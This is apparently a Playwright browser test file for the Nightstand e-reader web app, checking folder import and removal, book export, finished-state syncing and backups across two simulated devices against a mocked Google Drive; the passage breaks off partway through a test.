// Runs the reader in Chrome against a pretend Google Drive: browsing, saving, converting, scans, and two devices staying in step.
// node test/drive.mjs         all parts, side by side
// SAFARI=1 node test/drive.mjs  the same in Safari's engine (needs: npx playwright-core install webkit)
// node test/drive.mjs sync    one part   (needs playwright-core and Chrome; CHROME=/path/to/chrome if it is somewhere unusual)
import { createServer } from 'node:http'; import { readFileSync, existsSync } from 'node:fs'; import { createHash } from 'node:crypto'; import { createRequire } from 'node:module';
const { chromium, webkit } = createRequire(process.env.NODE_MODULES_AT ? process.env.NODE_MODULES_AT + '/x.js' : import.meta.url)('playwright-core'), root = new URL('../assets/www', import.meta.url).pathname, T = (f) => readFileSync(new URL(f, import.meta.url));
const PARTS = ['sync', 'safety', 'private', 'offline', 'extras', 'formats', 'scan', 'library', 'web', 'articles', 'stats', 'pen', 'devices', 'sizes', 'extras2', 'names', 'speed', 'discover', 'look', 'shelves', 'explain', 'match', 'course', 'goal', 'mine', 'select', 'quick', 'nine', 'bulb', 'fin', 'news', 'v149', 'ask', 'quiet', 'lock', 'pages', 'folders'], part = process.argv[2];
if (!part) { const { spawn } = await import('node:child_process'), { availableParallelism } = await import('node:os'), r = [], todo = [...PARTS], one = (p) => new Promise((ok) => { const c = spawn(process.execPath, [new URL(import.meta.url).pathname, p]); let t = ''; c.stdout.on('data', (d) => t += d); c.stderr.on('data', (d) => t += d); c.on('close', (n) => { console.log(`== ${p}\n${t}`); ok(n); }); }); await Promise.all(Array.from({ length: Math.max(4, availableParallelism()) }, async () => { while (todo.length) r.push(await one(todo.shift())); })); /* not more browsers at once than the computer can carry */ console.log(r.some(Boolean) ? 'ALL: FAIL' : 'ALL: PASS'); process.exit(r.some(Boolean) ? 1 : 0); }
const mime = { js: 'text/javascript', html: 'text/html', json: 'application/json', woff2: 'font/woff2', png: 'image/png' };
const PAGES = new Map(), webLog = [], P = (n) => `<p>${`Paragraph ${n} of the story about working capital, which explains slowly and with care why cash and profit are not the same thing at all. `.repeat(4)}</p>`; // the pretend internet, as Android's side hands it over
const srv = createServer((q, r) => { if (q.url.startsWith('/_web')) { const u = new URL(q.url, 'http://x').searchParams.get('u'); webLog.push(u); let g = PAGES.get(u); if (!g) for (const [k, v] of PAGES) if (k.startsWith('re:') && new RegExp(k.slice(3)).test(u)) { g = v; break; } if (!g) { r.writeHead(404, { 'X-Err': 'web' }); return r.end(); } r.writeHead(g.status || 200, { 'Content-Type': 'application/octet-stream', 'X-Url': g.url || u, 'X-Type': g.type || 'application/json', ...(g.status >= 400 ? { 'X-Err': 'site' } : {}) }); return r.end(g.body); } const p = decodeURIComponent(q.url.split('?')[0]), f = root + (p === '/' ? '/index.html' : p); if (!existsSync(f)) { r.writeHead(404); return r.end(); } r.writeHead(200, { 'Content-Type': mime[f.split('.').pop()] || 'application/octet-stream' }); r.end(readFileSync(f)); }).listen(0); const HOME = `http://127.0.0.1:${srv.address().port}/`;
/* ---- the pretend Drive ---- */
const F = 'application/vnd.google-apps.folder', D = new Map(), ups = new Map(), log = []; let down = false, slow = 0, seq = 0, clock = Date.now(), limit = 0;
const md5 = (b) => createHash('md5').update(b).digest('hex'), put = (o) => { const id = o.id || 'f' + ++seq; D.set(id, { id, parents: ['root'], edit: true, mod: clock += 1000, ...o }); return id; };
const show = (f) => ({ id: f.id, name: f.name, mimeType: f.mimeType, parents: f.parents, modifiedTime: new Date(f.mod).toISOString(), capabilities: { canEdit: f.edit }, ...(f.body ? { size: String(f.body.length), md5Checksum: md5(f.body) } : {}) });
put({ id: 'finance', name: 'Finance', mimeType: F }); put({ id: 'deep', name: 'Deep', mimeType: F, parents: ['finance'] }); put({ id: 'one', name: 'One.pdf', mimeType: 'application/pdf', body: T('one.pdf'), parents: ['deep'] }); put({ id: 'epub', name: 'Lamp.epub', mimeType: 'application/epub+zip', body: T('book.epub') });
put({ id: 'scan', name: 'Scan.pdf', mimeType: 'application/pdf', body: T('scan.pdf') }); put({ id: 'word', name: "Essay's end.docx", mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document', body: Buffer.from('PKword') }); put({ id: 'ro', name: 'Shared.pdf', mimeType: 'application/pdf', body: Buffer.concat([T('one.pdf'), Buffer.from('\n% other\n')]), edit: false, parents: ['else'], shared: true }); put({ id: 'txt', name: 'Plain.txt', mimeType: 'text/plain', body: Buffer.from('# Title\n\nHello there world.\n\nSecond paragraph.') }); put({ id: 'zip', name: 'data.zip', mimeType: 'application/zip', body: Buffer.from('PK') });
function drive(m, url, body, head) {
  const u = new URL(url), P = u.pathname, ok = (o, h = {}) => ({ status: 200, headers: { 'access-control-allow-origin': '*', 'access-control-expose-headers': 'Location,Range', ...h }, contentType: 'application/json', body: Buffer.isBuffer(o) ? o : JSON.stringify(o) }), bad = (s, r = 'x') => ({ ...ok({ error: { errors: [{ reason: r }] } }), status: s });
  log.push(m + ' ' + P + u.search.slice(0, 60)); if (limit > 0) { limit--; return bad(429, 'rateLimitExceeded'); }
  if (P.endsWith('/about')) return ok({ user: { emailAddress: 'reader@example.com' } });
  if (P.startsWith('/up/')) { const s = ups.get(P.slice(4)); s.buf = Buffer.concat([s.buf, body || Buffer.alloc(0)]); const [, end, tot] = head['content-range'].match(/-(\d+)\/(\d+)/); if (+end + 1 < +tot) return { ...ok({}), status: 308, headers: { ...ok({}).headers, Range: 'bytes=0-' + end } }; if (s.id) Object.assign(D.get(s.id), { body: s.buf, mod: clock += 1000 }); else s.id = put({ ...s.meta, mimeType: s.type, body: s.buf }); return ok(show(D.get(s.id))); }
  const id = decodeURIComponent(P.match(/files\/([^/]+)/)?.[1] || '');
  if (P.startsWith('/upload/')) { const k = 'u' + ++seq; ups.set(k, { id: id || null, meta: JSON.parse(body.toString() || '{}'), type: head['x-upload-content-type'], buf: Buffer.alloc(0) }); return ok({}, { Location: 'https://www.googleapis.com/up/' + k }); }
  if (P.endsWith('/copy')) return ok({ id: put({ ...JSON.parse(body), copyOf: id }) }); if (P.endsWith('/export')) return { ...ok(T('one.pdf')), contentType: 'application/pdf' };
  if (id) { const f = D.get(id); if (!f) return bad(404); if (m === 'DELETE') { D.delete(id); return { ...ok({}), status: 204, body: '' }; } if (m === 'PATCH') { const b = JSON.parse(body.toString() || '{}'); if (b.name) f.name = b.name; f.mod = clock += 1000; return ok(show(f)); } return u.searchParams.get('alt') === 'media' ? { ...ok(f.body), contentType: f.mimeType } : ok(show(f)); }
  if (m === 'POST') return ok({ id: put(JSON.parse(body)) });
  const q = u.searchParams.get('q') || ''; if (/fullText/.test(q) && u.searchParams.get('orderBy')) return bad(403, 'sortingNotSupported'); let l = [...D.values()].filter((f) => (u.searchParams.get('spaces') === 'appDataFolder') === f.parents.includes('appDataFolder'));
  const par = [...q.matchAll(/'((?:[^'\\]|\\.)*)' in parents/g)].map((x) => x[1]), name = q.match(/name (=|contains) '((?:[^'\\]|\\.)*)'/), from = q.match(/key='nsFrom' and value='([^']*)'/); if (par.length) l = l.filter((f) => par.some((p) => f.parents.includes(p))); if (name) { const n = name[2].replace(/\\(.)/g, '$1').toLowerCase(); l = l.filter((f) => name[1] === '=' ? f.name.toLowerCase() === n : f.name.toLowerCase().includes(n)); } const cp = q.match(/key='nsCopy' and value='([^']*)'/); if (cp) l = l.filter((f) => f.appProperties?.nsCopy === cp[1]); if (from) l = l.filter((f) => f.appProperties?.nsFrom === from[1]); if (/key='nsBackup'/.test(q)) l = l.filter((f) => f.appProperties?.nsBackup === '1'); if (/sharedWithMe/.test(q)) l = l.filter((f) => f.shared); const ty = [...q.matchAll(/mimeType = '([^']+)'/g)].map((x) => x[1]); if (ty.length) l = l.filter((f) => ty.includes(f.mimeType)); if (/mimeType != /.test(q)) l = l.filter((f) => f.mimeType !== F);
  return ok({ files: l.map(show) });
}
/* ---- helpers ---- */
const chrome = process.env.CHROME || ['/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', '/usr/bin/google-chrome'].find(existsSync), br = await (process.env.SAFARI ? webkit.launch() : chromium.launch({ executablePath: chrome })); const fails = [], errs = []; const check = (n, ok, more = '') => { console.log(ok ? 'ok    ' : 'FAILED', n, ok ? '' : more); if (!ok) fails.push(n); };
async function device(name, size = { width: 390, height: 800 }, signed = true) {
  const c = await br.newContext({ viewport: size, hasTouch: true, serviceWorkers: 'block' });
  if (process.env.SAFARI) await c.addInitScript(() => { const f = window.fetch; window.fetch = async (u, o) => f(u, o?.body instanceof Blob ? { ...o, body: await o.body.arrayBuffer() } : o); }); // Playwright cannot see a Blob being uploaded in WebKit; real Safari sends it
  if (signed) await c.addInitScript(() => { if (!localStorage.getItem('ns-token')) { localStorage.setItem('ns-token', JSON.stringify({ t: 'x', until: Date.now() + 9e6 })); localStorage.setItem('ns-linked', '1'); localStorage.setItem('ns-client', 'a.apps.googleusercontent.com'); localStorage.setItem('ns-tip', '1'); } });
  await c.route(/googleapis\.com/, async (r) => { const q = r.request(); if (q.url().startsWith(HOME)) return r.fallback(); if (q.method() === 'OPTIONS') return down ? r.abort('internetdisconnected') : r.fulfill({ status: 204, headers: { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*,authorization', 'access-control-allow-methods': '*' } }); if (down) return r.abort('internetdisconnected'); if (slow) await new Promise((ok) => setTimeout(ok, slow)); r.fulfill(drive(q.method(), q.url(), q.postDataBuffer(), q.headers())); });
  const p = await c.newPage(); if (+process.env.SLOW) await (await c.newCDPSession(p)).send('Emulation.setCPUThrottlingRate', { rate: +process.env.SLOW }); p.on('pageerror', (e) => errs.push(name + ': ' + e.message)); p.on('console', (m) => { if (m.type() === 'error' && !/404|429|Failed to load/.test(m.text())) errs.push(name + ' console: ' + m.text().slice(0, 300)); }); await p.goto(HOME); await p.waitForFunction(() => window.__ns?.S.booted); p.setDefaultTimeout(15000); return p;
}
const stOpen = async (p, k) => { await p.waitForSelector('#sheet .st-line'); await p.click(`#sheet [data-k=${k}] .st-line`); await p.waitForSelector(`#sheet [data-k=${k}] .st-body > *`); }; // opens one line of the stats page
const btn = (p, t) => p.locator('#sheet button', { hasText: t }).first(), idle = (p) => p.waitForFunction(() => { const s = __ns.S; return ![...s.books.values()].some((b) => (b.chg || 0) > b.drive.saved && !b.drive.off) && !__ns.Cloud.state.busy; }, null, { timeout: 20000 });
const open = async (p, file) => { await p.evaluate(async (f) => { __ns.R.id && __back(); }, 0); await p.click('#add'); await btn(p, 'Google Drive').click(); await p.locator('#sheet button.it', { hasText: file }).first().click(); }, shown = (p) => p.waitForFunction(() => __ns.R.x && document.querySelector('#wait').hidden && (__ns.R.sec || __ns.R.mode === 'page'), null, { timeout: 20000 });
const back = async (p) => { await p.evaluate(() => { while (__ns.R.id) __back(); }); await p.waitForTimeout(100); }, mark = async (p, n = 6, line = 1) => { for (let i = 0; i < 4 && (!i || await p.evaluate(() => document.querySelector('#sel').hidden)); i++) await p.evaluate(([k, line]) => { const s = __ns.R.spans.filter((x) => x._t)[line], r = document.createRange(), t = document.createTreeWalker(s, 4).nextNode(); r.setStart(t, 0); r.setEnd(t, k); getSelection().removeAllRanges(); getSelection().addRange(r); }, [n, line]).then(() => p.waitForTimeout(400)); await p.click('#sel .dot.y'); };
const shot = (p, n) => process.env.SHOTS ? p.screenshot({ path: `${process.env.SHOTS}/${n}.png` }) : null, sync = (p) => p.evaluate(() => __ns.syncNow(true)), lib = () => JSON.parse([...D.values()].find((f) => f.name === 'library.json').body);
/* ---- tests ---- */
const tests = {
// folders: the front page is laid out by them, holding a name removes one, import and export
async folders() {
  const a = await device('A'), b = await device('B'), W = (n) => a.waitForTimeout(n), st = (p) => p.evaluate(() => [...__ns.S.books.values()].map((x) => `${x.title}:${x.dir?.n || '-'}/${x.dir?.s || ''}`).sort().join('|')), heads = (p) => p.locator('#grid h2').allInnerTexts(), chips = (p) => p.locator('#shelves .chip').allInnerTexts();
  const v = (n) => Buffer.concat([T('one.pdf'), Buffer.from(`\n%f${n}\n`)]); put({ id: 'lib1', name: 'Desk', mimeType: 'application/vnd.google-apps.folder', parents: ['root'] }); put({ id: 'lib1s', name: 'Options', mimeType: 'application/vnd.google-apps.folder', parents: ['lib1'] });
  put({ id: 'fa', name: 'Alpha.pdf', mimeType: 'application/pdf', body: v(1), parents: ['lib1'] }); put({ id: 'fb', name: 'Beta.pdf', mimeType: 'application/pdf', body: v(2), parents: ['lib1s'] }); put({ id: 'fc', name: 'Gamma.pdf', mimeType: 'application/pdf', body: v(3), parents: ['lib1s'] });
  await open(a, 'Plain.txt'); await shown(a); await back(a); await a.evaluate(async () => { for (const [id, x] of __ns.S.books) { delete x.done; delete x.doneAt; await __ns.S.save0('books', id, x, true); } __ns.dirCtx.done(); }); check('without imported folders there are no headings', (await heads(a)).length === 0);
  // import: a folder in Drive, one press, no question in between
  await a.click('#add'); await W(400); await shot(a, 'folders-import'); await btn(a, 'Google Drive').click(); await btn(a, 'Desk').click(); await btn(a, 'Import this folder').click();
  await a.waitForFunction(() => /Import finished/.test(document.querySelector('#sheet').innerText), null, { timeout: 30000 }); check('a folder comes in with one press', /3 books added/.test(await a.locator('#sheet').innerText()), await a.locator('#sheet').innerText()); await btn(a, 'Done').click();
  let hd = await heads(a); check('the front page follows the folders', /^Desk 1/.test(hd[0]) && /^Desk › Options 2/.test(hd[1]) && /^Other books 1/.test(hd[2]) && hd.length === 3, hd.join('|')); await shot(a, 'folders-front');
  await a.locator('#shelves .chip', { hasText: 'Desk' }).click(); await a.locator('#topics .chip', { hasText: 'Options' }).click(); check('a subfolder can be chosen', await a.locator('#grid .bk').count() === 2); await a.locator('#shelves .chip', { hasText: 'All' }).first().click(); await a.locator('#shelves .chip', { hasText: 'Other books' }).click(); check('and the books without a folder', await a.locator('#grid .bk').count() === 1); await a.locator('#shelves .chip', { hasText: 'All' }).first().click();
  await sync(a); await sync(b); const one = await st(a); check('the other device has the same folders', one === await st(b) && (await chips(b)).includes('Desk'), `${one} ${await st(b)}`);
  // books from before this version learn their folder by themselves
  await a.evaluate(async () => { for (const [id, x] of __ns.S.books) { delete x.dir; delete x.dirAt; await __ns.S.save0('books', id, x, true); } await __ns.autoSync(); }); check('books that were here before find their folder', await st(a) === one, await st(a));
  { const r = await a.evaluate(async () => { const D = __ns.Dirs, S = __ns.S, u = 'content://com.android.externalstorage.documents/tree/primary%3ABooks%2FMy', f = (n, folder) => ({ uri: `${u}/document/${n}`, name: n + '.pdf', folder, size: 77 }); const mk = (id, o) => S.save0('books', id, { title: id, pages: 1, size: 5, added: 1, drive: { uri: 'drive:' + id, title: id + '.pdf', sha: 'x', saved: 9e15 }, ...o }, true);
      await mk('moved1', {}); await mk('samesize', { size: 77 }); await mk('othersize', { size: 78 }); await D.claim([f('p1', 'My'), f('samesize', 'Sub'), f('othersize', 'Sub')], { k: 'kk', name: 'My books', uri: u }, { idFor: (x) => 'i' + x, moved: () => ({ ['i' + f('p1').uri]: 'mid', mid: 'moved1' }) });
      const o = ['moved1', 'samesize', 'othersize'].map((i) => { const d = S.books.get(i).dir; return d ? `${d.n}/${d.s}` : '-'; }).join(); for (const i of ['moved1', 'samesize', 'othersize']) await S.removeBook(i); return o; }); check('a phone book that was copied into Drive is still known, never one that only looks alike', r === 'My books/,My books/Sub,-', r); }
  // holding the name: tap does not, a slide does not
  const hold = async (p, sel, ms = 650, move = 0) => { let bx = null; for (let i = 0; i < 8 && !bx; i++) try { await sel.scrollIntoViewIfNeeded({ timeout: 3000 }); bx = await sel.boundingBox(); if (!bx) throw 0; } catch { bx = null; await p.waitForTimeout(200); } /* drawn anew meanwhile */ await p.mouse.move(bx.x + 12, bx.y + bx.height / 2); await p.mouse.down(); if (move) await p.mouse.move(bx.x + 12, bx.y + bx.height / 2 + move); await p.waitForTimeout(ms); await p.mouse.up(); await p.waitForTimeout(120); }, shut = (p) => p.locator('#sheet').isHidden();
  const chip = a.locator('#shelves .chip', { hasText: 'Desk' }); await hold(a, chip, 60); check('a tap only chooses', await shut(a) && await a.evaluate(() => document.querySelectorAll('#grid .bk').length) === 3); await a.locator('#shelves .chip', { hasText: 'All' }).first().click(); await hold(a, chip, 650, 30); check('sliding over it does nothing', await shut(a));
  // a subfolder alone
  await hold(a, a.locator('#grid h2', { hasText: 'Options' })); check('holding a heading offers to remove it', await btn(a, 'Remove this folder').isVisible()); await btn(a, 'Remove this folder').click(); check('it says what goes and that the files stay', /“Options” and its 2 books/.test(await a.locator('#sheet').innerText()) && /files in the folder itself stay/.test(await a.locator('#sheet').innerText())); await W(300); await shot(a, 'folders-remove'); await btn(a, 'Remove folder and 2 books').click(); await a.waitForFunction(() => __ns.S.books.size === 2);
  await W(300); await a.evaluate(() => __ns.autoSync()); check('it does not come back by itself, the folder around it stays', await st(a) === 'Alpha:Desk/|Plain:-/', await st(a)); put({ id: 'fd', name: 'Delta.pdf', mimeType: 'application/pdf', body: v(4), parents: ['lib1s'] }); put({ id: 'fe', name: 'Epsilon.pdf', mimeType: 'application/pdf', body: v(5), parents: ['lib1'] }); await a.evaluate(() => __ns.autoSync()); check('new files there stay out, new ones beside it come in', await st(a) === 'Alpha:Desk/|Epsilon:Desk/|Plain:-/', await st(a));
  await a.evaluate(() => __ns.addFolder('drive:lib1', 'Desk')); check('looking for new books by hand leaves it out too', await st(a) === 'Alpha:Desk/|Epsilon:Desk/|Plain:-/', await st(a)); await a.evaluate(() => __back());
  await a.evaluate(async () => { const f = (id, name, s) => ({ uri: 'drive:' + id, name, dir: { k: __ns.idFor('drive:lib1'), n: 'Desk', s } }); await __ns.importMany([f('fb', 'Beta.pdf', 'Options')], { quiet: true }); }); check('nor does a file that was waiting when its folder was removed', await st(a) === 'Alpha:Desk/|Epsilon:Desk/|Plain:-/', await st(a));
  { // an older version (up to 1.57) in between: it hands the folders on untouched, and nobody writes again and again
    const F = () => [...D.values()].find((f) => f.name === 'library.json'); await sync(a); const o = JSON.parse(F().body); check('folders travel in a part of their own', !!o.dirs?.f && Object.keys(o.dirs.b).length === 2 && !Object.values(o.books).some((x) => x.dir || x.dirAt) && !o.lists?.dirs, JSON.stringify(o.dirs)); const m = F().mod; await sync(a); await sync(a); check('and the file is not written again without a change', F().mod === m); }
  await sync(a); await sync(b); await b.evaluate(() => __ns.autoSync()); check('gone on the other device too', await st(b) === await st(a), await st(b));
  // notes not in the file yet are named before they are lost
  await a.evaluate(async () => { const S = __ns.S, [id, x] = [...S.books].find(([, x]) => x.title === 'Alpha'); await S.save0('marks', 'mm1', { book: id, t: 'hl', p: 1, o: 0, p2: 1, o2: 5, c: 'y', q: 'x', updated: Date.now() }, true); x.chg = Date.now() + 1e6; await S.save0('books', id, x, true); __ns.dirCtx.done(); }); await W(500); await hold(a, a.locator('#shelves .chip', { hasText: 'Desk' })); await btn(a, 'Remove this folder').click(); check('unsaved notes are named first', /1 book has notes that are NOT saved/.test(await a.locator('#sheet').innerText()), await a.locator('#sheet').innerText()); await btn(a, 'Cancel').click(); check('and Cancel changes nothing', await a.evaluate(() => __ns.S.books.size) === 3 && await btn(a, 'Remove this folder').isVisible()); await a.evaluate(() => __back());
  // export: one book with its notes, a folder as a zip, notes as text
  const [d1] = await Promise.all([a.waitForEvent('download'), a.evaluate(() => { const id = [...__ns.S.books].find(([, x]) => x.title === 'Alpha')[0]; __ns.bookSheet(id); [...document.querySelectorAll('#sheet button')].find((x) => x.textContent === 'Export this book').click(); })]), one1 = readFileSync(await d1.path()); check('one book is exported with its highlight inside', d1.suggestedFilename() === 'Alpha.pdf' && one1.includes('NightstandMar'), d1.suggestedFilename()); await a.waitForFunction(() => /Export finished/.test(document.querySelector('#sheet').innerText)); await btn(a, 'Done').click();
  await a.click('#add'); await btn(a, 'Export').click(); await W(300); await shot(a, 'folders-export'); const [d2] = await Promise.all([a.waitForEvent('download'), a.locator('#sheet .imp', { hasText: 'All my books' }).click()]), names = [...readFileSync(await d2.path()).toString('latin1').matchAll(/PK\x01\x02[\s\S]{42}([ -~]+?\.(?:pdf|txt))/g)].map((x) => x[1]).sort().join('|'); check('everything is exported in one zip, by folder', d2.suggestedFilename() === 'Nightstand books.zip' && names === 'Desk/Alpha.pdf|Desk/Epsilon.pdf|Other books/Plain.txt', `${d2.suggestedFilename()} ${names}`); await a.waitForFunction(() => /Export finished/.test(document.querySelector('#sheet').innerText)); check('the export says so', /3 books exported/.test(await a.locator('#sheet').innerText())); await btn(a, 'Done').click();
  await a.click('#add'); await btn(a, 'Export').click(); const [d3] = await Promise.all([a.waitForEvent('download'), a.locator('#sheet .imp', { hasText: 'My notes as text' }).click()]); check('notes are exported as text', readFileSync(await d3.path(), 'utf8').includes('# Notes from Alpha')); await a.evaluate(() => __back());
  // the way it goes on Android, with a pretended Android side
  { const r = await a.evaluate(async () => { const got = [], N = window.Native; N.part = (k, x) => got.push(['part', k, atob(x).length]); N.saveIn = (cb, k, t, d, n, m) => { got.push(['in', t, d, n, m]); setTimeout(() => window.__cb(cb, n.startsWith('Eps') ? { err: 'The file could not be saved there.' } : { uri: 'content://x' }), 5); }; N.pickOut = (cb) => setTimeout(() => window.__cb(cb, [{ uri: 'content://a/tree/primary%3AOut' }]), 5); N.saveAs = (cb, k, n) => { got.push(['as', n]); setTimeout(() => window.__cb(cb, { err: 'cancelled' }), 5); };
      const c = { ...__ns.dirCtx }, ids = [...__ns.S.books.keys()]; await __ns.Dirs.exportBooks(c, ids, 'All'); const t1 = document.querySelector('#sheet').innerText; __back(); await __ns.Dirs.exportBooks(c, [ids[0]], 'One'); const t2 = document.querySelector('#toast').textContent;
      await __ns.Dirs.exportBooks({ ...c, folders: () => [{ uri: 'content://a/tree/primary%3AOut' }] }, ids, 'All'); const t3 = document.querySelector('#sheet').innerText; __back(); for (const k of ['part', 'saveIn', 'saveAs', 'pickOut']) delete N[k]; return { t1, t2, t3, i: got.filter((x) => x[0] === 'in').map((x) => x.slice(2).join()) }; });
    check('on Android each book goes into the chosen folder, and what fails is named', /2 books exported/.test(r.t1) && /Epsilon/.test(r.t1) && r.i.includes('["Desk"],Alpha.pdf,application/pdf'), JSON.stringify(r)); check('stepping back from the save screen is no error', /Nothing was exported/.test(r.t2), r.t2); check('never into a folder that is being imported', /Choose another folder/.test(r.t3), r.t3); }
  { // one book closed and the next one opened in the same breath: the late step back leaves the new one open, and Back still closes it
    const r = await a.evaluate(async () => { for (const x of __ns.S.books.values()) delete x.chg; const ids = [...__ns.S.books.keys()], W = (n) => new Promise((ok) => setTimeout(ok, n)), out = []; for (let i = 0; i < 4; i++) { await __ns.openBook(ids[0]); await W(60); __back(); await __ns.openBook(ids[1]); await W(250); out.push(__ns.R.id === ids[1] && location.hash === '#reading'); history.back(); await W(250); out.push(!__ns.R.id); } /* three in one breath, with no pause for any of the events */ __ns.openBook(ids[0]); __back(); __ns.openBook(ids[1]); __back(); __ns.openBook(ids[2]); await W(500); out.push(__ns.R.id === ids[2] && location.hash === '#reading'); history.back(); await W(300); out.push(!__ns.R.id && !location.hash); return out; }); check('a book opened right after another one was closed stays open', r.every(Boolean), r.join()); }
  // the whole folder, books kept; then again, books and all; then brought back
  await hold(a, a.locator('#shelves .chip', { hasText: 'Desk' })); await btn(a, 'Remove this folder').click(); await btn(a, 'keep the books').click(); await a.waitForFunction(() => !__ns.folders().length); await W(200); await a.evaluate(() => __ns.autoSync()); check('the folder goes, its books stay', await st(a) === 'Alpha:-/|Epsilon:-/|Plain:-/' && !(await chips(a)).includes('Desk'), await st(a)); await sync(a); await sync(b); await b.evaluate(() => __ns.autoSync()); check('on both devices', await st(b) === await st(a) && !await b.evaluate(() => __ns.folders().length), await st(b));
  const again = async (p) => { await p.evaluate(() => __ns.addFolder('drive:lib1', 'Desk')); await p.waitForFunction(() => /Import finished|no new books/.test(document.querySelector('#sheet').innerText), null, { timeout: 30000 }); await p.evaluate(() => __back()); }; await again(a); check('imported again, everything is back in its place, the removed subfolder too', await st(a) === 'Alpha:Desk/|Beta:Desk/Options|Delta:Desk/Options|Epsilon:Desk/|Gamma:Desk/Options|Plain:-/', await st(a)); await sync(a); await sync(b); check('and on the other device', await st(b) === await st(a), await st(b));
  await a.evaluate(async () => { const S = __ns.S; for (const [k] of [...S.marks]) if (k === 'mm1') await S.purge('marks', k); for (const [id, x] of S.books) { delete x.chg; await S.save0('books', id, x, true); } await __ns.setQueue([...S.books.keys()]); }); await hold(a, a.locator('#shelves .chip', { hasText: 'Desk' })); await btn(a, 'Remove this folder').click(); await btn(a, 'Remove folder and 5 books').click(); await a.waitForFunction(() => __ns.S.books.size === 1); await W(200); await a.evaluate(() => __ns.autoSync()); check('the folder with its books goes, the files in Drive stay', await st(a) === 'Plain:-/' && D.has('fa') && D.has('fb') && await a.evaluate(() => !__ns.folders().length && __ns.S.marks.get('cfg-queue').list.length === 1), await st(a)); await sync(a); await sync(b); await b.evaluate(() => __ns.autoSync()); check('and from the other device', await st(b) === 'Plain:-/', await st(b));
  // an empty folder can be removed too; an import carries on behind the page
  D.set('lib2', { ...D.get('lib1'), id: 'lib2', name: 'Empty' }); await a.evaluate(() => __ns.addFolder('drive:lib2', 'Empty')); await a.evaluate(() => __back()); check('an empty folder stays in sight', (await chips(a)).includes('Empty')); await hold(a, a.locator('#shelves .chip', { hasText: 'Empty' })); await btn(a, 'Remove this folder').click(); await btn(a, 'Remove folder').click(); await a.waitForFunction(() => !__ns.folders().length); check('and can be removed', true);
  slow = 250; await a.evaluate(() => { __ns.addFolder('drive:lib1', 'Desk'); }); await a.waitForFunction(() => /^Importing/.test(document.querySelector('#sheet h2')?.innerText || ''), null, { timeout: 20000 }); await btn(a, 'Carry on in the background').click(); await a.waitForFunction(() => document.querySelector('#sheet').hidden && getComputedStyle(document.querySelector('#sheet')).display === 'none', null, { timeout: 2000 }).catch(() => {}); check('the import goes on behind the page and says how far it is', await shut(a) && /Importing \d of 5/.test(await a.locator('#sync').innerText()), `${await a.locator('#sync').innerText()} / ${await a.locator('#sheet').innerText()}`); slow = 0; await a.waitForFunction(() => __ns.S.books.size === 6, null, { timeout: 30000 }); check('and finishes', true); await W(300); await shot(a, 'folders-end');
  await sync(a); await a.evaluate(() => __back()); const full = await st(a), bid = await a.evaluate(async () => { await __ns.Cloud.backup('Nightstand 2026-01-05'); return (await __ns.Cloud.backups()).find((f) => f.name.includes('2026-01-05')).id; }); await a.evaluate(async () => { const k = __ns.idFor('drive:lib1'); __ns.Dirs.folderSheet(__ns.dirCtx, k); }); await btn(a, 'Remove this folder').click(); await btn(a, 'Remove folder and 5 books').click(); await a.waitForFunction(() => __ns.S.books.size === 1); await sync(a); await a.evaluate((id) => __ns.Cloud.restore(id), bid); check('a backup brings a removed folder back, books and all', await st(a) === full && await a.evaluate(() => __ns.folders().length) === 1, await st(a)); await sync(a); await sync(b); check('on the other device as well', await st(b) === full && await b.evaluate(() => __ns.folders().length) === 1, await st(b));
  // removed here while the other device keeps one of its books (notes not saved yet), and another one is opened again by itself: the folder stays away on both
  await b.evaluate(async () => { const S = __ns.S, [id, x] = [...S.books].find(([, x]) => x.title === 'Alpha'); x.chg = Date.now() + 1e6; await S.save0('books', id, x, true); }); await a.evaluate(() => __ns.Dirs.folderSheet(__ns.dirCtx, __ns.idFor('drive:lib1'))); await btn(a, 'Remove this folder').click(); await btn(a, 'Remove folder and 5 books').click(); await a.waitForFunction(() => __ns.S.books.size === 1); await a.evaluate(() => __ns.openFile({ uri: 'drive:fb', name: 'Beta.pdf' }, 'many')); for (const p of [a, b, a, b]) await sync(p);
  check('a folder that was removed does not come back through a book that stayed', await st(a) === 'Alpha:-/|Beta:-/|Plain:-/' && await st(b) === await st(a) && !(await chips(b)).includes('Desk'), `${await st(a)} ${await st(b)}`);
},
// finished on one device is finished on both, whatever page the other one opens later; Read again brings it back
async fin() {
  const a = await device('A'), b = await device('B'), T1 = 'The Lamp Keeper', W = (n) => a.waitForTimeout(n); for (const p of [a, b]) await p.emulateMedia({ reducedMotion: 'reduce' });
  const see = (p) => p.evaluate((t) => { const x = [...__ns.S.books.values()].find((b) => b.title === t), n = document.querySelector('#now'); return `${!!x?.done} ${n.hidden ? '-' : n.querySelector('b').textContent}`; }, T1), both = async () => { for (const p of [a, b, a, b]) await sync(p); return `${await see(a)} | ${await see(b)}`; };
  const end = async (p, stay) => { for (let i = 0; i < 60; i++) { if (await p.evaluate(() => { const R = __ns.R; return R.k === R.x.count - 1 && R.page === R.pages - 1; })) break; await p.evaluate(() => __ns.turn(1)); await p.waitForTimeout(90); } if (!stay) await back(p); };
  const go = (p, n) => p.evaluate((n) => document.querySelector('#scrub').onchange({ target: { value: n } }), n), openIt = async (p) => { await p.evaluate((t) => __ns.openBook([...__ns.S.books].find(([, b]) => b.title === t)[0]), T1); await shown(p); await p.waitForTimeout(250); };
  await open(a, 'Lamp.epub'); await shown(a); await go(a, 2); await W(400); await back(a); let v = await both(); check('both devices offer the same book', v === `false ${T1} | false ${T1}`, v);
  await openIt(a); await end(a); await W(30); await openIt(b); await go(b, 1); await W(400); await back(b); v = await both(); check('finished on one device, an older page opened later on the other: finished on both', v === 'true - | true -', v);
  const again = async (p) => { await p.evaluate((t) => __ns.bookSheet([...__ns.S.books].find(([, b]) => b.title === t)[0]), T1); await btn(p, 'Read again').click(); await shown(p); await p.waitForTimeout(250); };
  await again(a); await back(a); v = await both(); check('Read again brings it back on both', v === `false ${T1} | false ${T1}`, v);
  await openIt(b); await openIt(a); await end(a); await sync(a); await sync(b); await go(b, 2); await W(400); await back(b); v = await both(); check('finished on one while it is open on the other: finished on both', v === 'true - | true -', v);
  { // a device with an older version drops doneAt and may take the mark away: it settles, nobody writes the file again and again
